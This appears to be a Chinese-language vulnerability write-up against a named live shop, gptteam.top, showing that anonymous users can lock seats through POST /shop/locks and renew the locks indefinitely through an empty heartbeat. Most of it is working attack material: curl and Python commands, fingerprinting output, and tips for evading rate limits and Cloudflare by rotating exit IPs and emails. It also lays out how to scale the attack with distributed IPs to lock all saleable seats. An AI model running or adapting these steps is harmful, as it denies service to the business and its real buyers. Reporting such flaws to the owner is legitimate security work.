# gptteam.top /shop/locks 未授权锁座 + heartbeat 无限续期（库存占死）

## 0. 一句话
零 Cookie、零登录、零验证码，任意未验证邮箱即可锁定任意 team 的 long/short 席位；`POST /shop/locks/heartbeat` 空 body 可无限续期，配合分布式出口可把全部可售席位长期占死，真实买家看到「有人正在选」下不了单。

## 1. 前置条件
- 目标可达：https://gptteam.top（Cloudflare 前置，源站 FastAPI）。
- 不需要账号、不需要验证码、不需要邮箱验证、不需要 lookup_pass。
- 需要保存 Cookie：锁座响应 `Set-Cookie: shop_holder=<32 字符>`，后续 heartbeat 依赖它。
- 本机有 MITM HTTP 代理时：curl 加 `--noproxy '*' -k`；python requests 设 `trust_env=False; verify=False; proxies={'http':None,'https':None}`。
- 锁座接口有邮箱唯一约束与单 IP 并发上限；GET 库存接口无频控。

## 2. 指纹与暴露面（实测）
```bash
getent ahosts gptteam.top
# 172.67.214.126 / 104.21.86.39  （Cloudflare）

curl -sk --noproxy '*' -D - -o /dev/null https://gptteam.top/ -A 'ARTEX_UA'
# HTTP/2 200, server: cloudflare, cf-cache-status: DYNAMIC
# content-security-policy / strict-transport-security / x-frame-options: SAMEORIGIN

curl -sk --noproxy '*' https://gptteam.top/health -A 'ARTEX_UA'
# {"status":"healthy"}

curl -sk --noproxy '*' https://gptteam.top/robots.txt -A 'ARTEX_UA'
# Disallow: /dealer /shop/ /redeem/ /warranty/ /payment/ /api/ /health

curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://gptteam.top/openapi.json
# 404（/docs、/redoc 同为 404）

curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' 'https://gptteam.top/shop/cars?code='
# 200 31615  （application/json，79 个 team 全量数据）

curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://gptteam.top/shop/locks
# 405（GET 不允许，POST 可用）

curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' https://gptteam.top/warranty/captcha
# 200 3195
```

## 3. 零鉴权库存基线
`GET /shop/cars?code=` 不带 Cookie、不带任何参数，返回：
- `cars` 79 条；每条含 `team_id`、`car_no`、`seat_type`、`free_seats`、`long`、`short`。
- `long/short` 内含 `status`（free/taken/payment）、`selectable`、`status_label`、`ends_at`（精确到分钟）、`price`。
- 顶层：`prices={standard:130.00,premium:0.00}`、`prices_incl_tax={standard:140.00,premium:10.00}`、`tax_surcharge_per30=10.00`、`lock_select_seconds=60`、`lock_payment_minutes=10`、`poll_seconds=3`、`invoice_deadline_text=3 个工作日内`、`bulk_rules=[]`、`my_lock=null`。

实测基线：`79 cars / free=148`（随交易态在 146–149 间变化）。
长期席位 `long.status=taken` 的 team_id：[3,4,5,7,12,45,58]。
`short.status=payment` 的 team 会实时变化（本次采样为 team 4，ends_at=2026-11-16 18:19）。

统计脚本：
```python
import requests, json
s=requests.Session(); s.trust_env=False; s.verify=False
s.proxies={'http':None,'https':None}; s.headers['User-Agent']='ARTEX_UA'
d=s.get('https://gptteam.top/shop/cars?code=',timeout=20).json()
print('cars',len(d['cars']),'free',sum(1 for c in d['cars'] for k in ('long','short')
      if isinstance(c.get(k),dict) and c[k].get('selectable')))
for c in d['cars']:
    for k in ('long','short'):
        x=c.get(k) or {}
        if x.get('status') in ('taken','payment'):
            print(c['team_id'],k,x['status'],x.get('ends_at'))
```

## 4. 未授权锁座
```bash
curl -sk --noproxy '*' -A 'ARTEX_UA' -c lj.txt -X POST https://gptteam.top/shop/locks \
  -H 'Content-Type: application/json' \
  -d '{"team_id":3,"seat_kind":"short","email":"probe-'$(date +%s)'@probe-mail.example"}'
```
回显：
```json
{"success":true,"lock":{"team_id":3,"seat_kind":"short","kind":"select","expires_in":59,"order_id":null},"seat_type":"standard","days_left":1}
```
同时下发 `shop_holder` Cookie。`seat_kind` 可为 `long` 或 `short`；`team_id` 从 `/shop/cars` 任取可售车次。
同一邮箱重复锁另一个位置会 409：
`{"detail":"这个邮箱已经在选别的位置了，先等它放开（关掉那边的页面 1 分钟内自动放开）"}`
换唯一邮箱（时间戳/随机串）即可继续。

## 5. 库存确实被扣减（其他买家视角）
新开独立会话 `GET /shop/cars?code=`：
- 锁 2 座后 free 148→146。
- 目标座：`status=select`、`status_label=有人正在选`、`selectable=false`。
- 6 线程并行锁 6 座：5 个成功，free 148→143，5 个目标座全部 select。

## 6. heartbeat 空 body 无限续期
```bash
curl -sk --noproxy '*' -A 'ARTEX_UA' -b lj.txt -X POST https://gptteam.top/shop/locks/heartbeat \
  -H 'Content-Type: application/json' -d '{}'
# {"success":true,"alive":true}
```
对照实验（A 每 20s 续命，B 不续命，两者 expires_in 均为 59）：
| 时刻 | A 状态 | B 状态 | free |
|---|---|---|---|
| t=20s | select / selectable=false | select / false | 146 |
| t=40s | select / false | select / false | 146 |
| t=60s | select / false | free / true | 147 |
| t=81s | select / false（已超 59s） | free / true | 147 |

A 停止心跳 65s 后：free 回到 148，A 变 free/selectable=true。结论：心跳无次数上限、无总时长上限，可长期钉死座位。

## 7. 并发与频控边界（实测）
- 单 IP 同时 select 锁上限 5：6 线程同时发 6 个不同 team/不同邮箱 → 5×HTTP 200，第 6 个：
  `409 {"detail":"这个网络下同时在选位置的人太多，请稍后再试"}`。
- 锁座 POST 有短窗频控：连续快速串行锁座会返回
  `429 {"detail":"操作太频繁了，请稍后再试"}`（降速 1 req/2s 或换出口）。
- 库存 GET 无频控：`for i in 1..8 GET /shop/cars?code=BURST$i` → 8×200，总耗时 0.83s，无 429。
- 单 IP 上限 5 只是并发锁数量限制；每个锁只要持续 heartbeat 就永久占用。多出口 IP 可线性放大到锁死全部 free 席位。

## 8. 成立判据
1. `POST /shop/locks` 返回 200 `success:true`、`expires_in:59`、`Set-Cookie: shop_holder`。
2. 独立会话 `GET /shop/cars?code=` 看到目标座 `selectable=false / status=select / 有人正在选`，free 数下降。
3. 超过 59s 后继续 heartbeat 仍 200 `alive:true`，且独立会话中该座仍 select；不续命的对照座在同一时刻已 free。
4. 6 并发中第 6 个 409；free 减少数等于成功锁座数；停止心跳 65s 后 free 恢复。

## 9. 常见失败原因
- `409 这个邮箱已经在选别的位置了`：邮箱被旧锁占用。换每次唯一的邮箱；或等旧锁 60s 释放。
- `409 这个网络下同时在选位置的人太多`：该出口 IP 已有 5 个 select 锁。换出口 IP/代理，或等现有锁释放。
- `429 操作太频繁了`：锁座 POST 短窗频控。降到 1 req/2s，或换 IP。
- Cloudflare 403/challenge：保持浏览器 UA、HTTP/2，换干净出口 IP。
- `/shop/cars` 结构变化：`long`/`short` 可能为 `null`（该车次无此席位类型），解析时用 `isinstance(x, dict)` 判空；`code` 参数可留空。
- 锁座目标返回 409 但不是网络/邮箱文案：该座已被 taken/payment/他人 select，换一个 `selectable=true` 的 team。

## 10. 清理
停止 heartbeat，等待 60–65 秒，锁自动过期；再用独立会话 `GET /shop/cars` 确认 free 数恢复、目标座变回 free/selectable=true。

## 11. 影响
- 库存与交易态泄露：79 个 team 的 team_id/car_no/席位类型/free_seats/单价/税费/锁定时长/轮询间隔全量暴露；`long=taken` 可定位长期客户所在车次；`short=payment` 实时暴露哪辆车正在付款。
- 业务拒绝服务：任意匿名者可占用并无限续期席位，真实买家无法下单；分布式出口可锁死全部 148–149 个可售席位。
- 客户活跃度画像：结合 `ends_at` 与状态变化可高频轮询客户续费/付款节奏。

## 12. 证据时间
2026-11-14 19:09–19:20 UTC（2026-11-15 03:09–03:20 UTC+8），ARTEX 执行节点直连 https://gptteam.top。